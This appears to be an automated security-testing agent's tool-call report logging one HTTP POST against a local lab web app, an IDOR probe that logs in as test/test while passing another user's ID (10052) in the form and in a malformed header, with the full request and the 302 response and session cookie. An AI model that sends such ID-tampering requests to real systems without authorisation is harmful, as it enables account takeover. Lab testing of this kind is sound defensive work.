# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-6
- **Identifier**: idor_password_test_user_id_100
- **Call ID**: 3IbHXgAqsJIUVU278CoddcWP13c

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: '\nX-UserId: 10052\n'
https: auto
method: POST
post-params: username=test&password=test&user_id=10052
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32773/password/test
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32773/password/test)
[info] request packet (315 bytes):
POST /password/test HTTP/1.1
Host: 127.0.0.1:32773
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
\nX-UserId: 10052\n
Content-Type: application/x-www-form-urlencoded
Content-Length: 41

username=test&password=test&user_id=10052
[info] remote 127.0.0.1:32773 is open
[info] dns: 119ns, connect: 212.675µs, server: 11.9855ms, total: 23.342464ms
[info] response: HTTP/1.1 302 FOUND (body size: 207)
[info] response packet [size:582] saved to /home/djx/yakit-projects/temp/http-response-1535561183.txt
[info] response packet (582 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 03 Dec 2026 17:59:48 GMT
Content-Type: text/html; charset=utf-8
Location: /dashboard
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.apMeFA.oQVp6lscmAyXYRrGQprW6V_-U8k; HttpOnly; Path=/
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/dashboard">/dashboard</a>. If not, click the link.

``````````

## STDERR

(empty)
